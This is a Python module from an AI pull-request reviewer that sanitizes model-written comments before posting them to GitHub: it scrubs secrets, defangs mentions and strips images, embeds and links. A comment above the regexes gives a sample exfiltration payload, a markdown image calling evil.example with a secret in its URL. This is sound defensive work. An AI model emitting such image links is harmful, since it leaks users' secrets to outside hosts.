import re
from collections import Counter

from app.schemas.diff import SkippedFile
from app.services.comment_filter import SEVERITY_RANK
from app.services.position_mapper import MappedComment
from app.services.redact import scrub

MAX_NAMES_PER_REASON = 5
MAX_COMMENT_CHARS = 2000

SUPPRESSION_TEXT = {
    "low_confidence": "low confidence",
    "duplicate": "duplicate",
    "over_cap": "over the comment limit",
    "file_not_in_diff": "unknown file",
    "line_not_in_diff": "outside the diff",
}


def _plural(n: int, word: str) -> str:
    return f"{n} {word}{'' if n == 1 else 's'}"


def marker_for(head_sha: str) -> str:
    """Hidden HTML comment in the review body. Before posting we look for it on the PR, so a
    crash between 'GitHub accepted the review' and 'we saved that' cannot double-post."""
    return f"<!-- ai-pr-reviewer:sha={head_sha.lower()} -->"


def defang_mentions(text: str) -> str:
    """Insert an invisible character after '@' so model-written text can never ping a user
    or team on GitHub."""
    return re.sub(r"(?<![\w`])@(?=[A-Za-z0-9])", "@\u200b", text)


# Markup that makes GitHub (or the reader's browser) fetch something by itself. An image URL is
# the classic way to smuggle data out: ![x](https://evil.example/?q=<secret>) is requested the
# moment the comment is displayed. Model-written text is untrusted, so these are removed.
_MD_IMAGE = re.compile(r"!\[([^\]]*)\]\([^)]*\)")
_MD_IMAGE_REF = re.compile(r"!\[([^\]]*)\]\[[^\]]*\]")
_MD_REF_DEFINITION = re.compile(r"(?m)^[ \t]{0,3}\[[^\]]+\]:[ \t]*\S+.*$")
_HTML_EMBED = re.compile(
    r"(?is)<\s*/?\s*(img|picture|source|video|audio|iframe|embed|object|link|script|style|svg)\b[^>]*>?"
)
_MD_LINK = re.compile(r"(?<!!)\[([^\]]+)\]\((\s*[^)\s]+)[^)]*\)")


def neutralize_markup(text: str) -> str:
    """Strip auto-loading content from untrusted text and make links inert: an image becomes
    its alt text, embeds are dropped, and [text](url) becomes: text (`url`), shown but not
    clickable, so a reader sees where a link goes before deciding to follow it."""
    text = _MD_IMAGE.sub(
        lambda m: f"[image removed: {m.group(1)[:60]}]" if m.group(1) else "[image removed]", text
    )
    text = _MD_IMAGE_REF.sub("[image removed]", text)
    text = _MD_REF_DEFINITION.sub("", text)
    text = _HTML_EMBED.sub("", text)
    return _MD_LINK.sub(lambda m: f"{m.group(1)} (`{m.group(2).strip()[:200]}`)", text)


def safe_inline(text: str, limit: int = 120) -> str:
    """Make an untrusted string (a file name) safe inside a markdown code span."""
    cleaned = re.sub(r"[\x00-\x1f`]", "'", text)
    return cleaned if len(cleaned) <= limit else cleaned[: limit - 1] + "…"


def render_inline(m: MappedComment) -> str:
    c = m.comment
    # scrub first (a credential must not survive in ANY form), then neutralise the markup,
    # then defang mentions. The limit applies last, so a cut can never split a replacement.
    text = defang_mentions(neutralize_markup(scrub(c.comment)))[:MAX_COMMENT_CHARS]
    parts = [
        f"**{c.severity.capitalize()} · {c.category}** · confidence {round(c.confidence * 100)}%"
    ]
    parts.append(text)
    if m.relocated:
        parts.append(
            f"_The model pointed at line {m.original_line}; moved to the nearest changed line._"
        )
    return "\n\n".join(parts)


def render_fallback_list(selected: list[MappedComment]) -> str:
    """Used when GitHub rejects the inline comments: the same findings, as plain text."""
    lines = ["### Comments (could not be attached inline)"]
    for m in selected:
        lines.append(
            f"- `{safe_inline(m.path)}:{m.line}` — {render_inline(m).replace(chr(10), ' ')}"
        )
    return "\n".join(lines)


def build_summary(
    *,
    head_sha: str,
    reviewed_files: int,
    total_chunks: int,
    failed_chunks: int,
    posted: list[MappedComment],
    skipped_files: list[SkippedFile],
    suppressed_reasons: list[str],
    max_comments: int,
    model: str,
    prompt_version: str,
) -> str:
    out = ["## AI review summary", ""]
    out.append(
        f"Reviewed **{_plural(reviewed_files, 'file')}** at `{head_sha.lower()[:7]}`. "
        f"Posted **{_plural(len(posted), 'inline comment')}**."
    )

    if posted:
        counts = Counter(m.comment.severity for m in posted)
        out += ["", "| Severity | Comments |", "|---|---|"]
        out += [f"| {sev} | {counts[sev]} |" for sev in SEVERITY_RANK if counts[sev]]

    if suppressed_reasons:
        reasons = Counter(suppressed_reasons)
        parts = [
            f"{n} {SUPPRESSION_TEXT.get(reason, reason)}" for reason, n in reasons.most_common()
        ]
        out += ["", f"**Filtered out ({sum(reasons.values())}):** " + ", ".join(parts) + "."]
        if reasons.get("over_cap"):
            out[-1] += f" At most {max_comments} comments are posted per review."

    if skipped_files:
        by_reason: dict[str, list[str]] = {}
        for f in skipped_files:
            by_reason.setdefault(f.reason, []).append(f.path)
        out += ["", f"**Not reviewed ({_plural(len(skipped_files), 'file')}):**"]
        for reason, paths in sorted(by_reason.items()):
            shown = ", ".join(f"`{safe_inline(p)}`" for p in paths[:MAX_NAMES_PER_REASON])
            extra = len(paths) - MAX_NAMES_PER_REASON
            out.append(
                f"- {reason.replace('_', ' ')}: {shown}"
                + (f" and {extra} more" if extra > 0 else "")
            )

    if failed_chunks:
        out += [
            "",
            f"⚠️ {failed_chunks} of {total_chunks} parts of this diff could not be reviewed, "
            "so this review may be incomplete.",
        ]

    out += ["", f"<sub>Model `{safe_inline(model)}` · prompt `{safe_inline(prompt_version)}`</sub>"]
    out += ["", marker_for(head_sha)]
    return "\n".join(out)
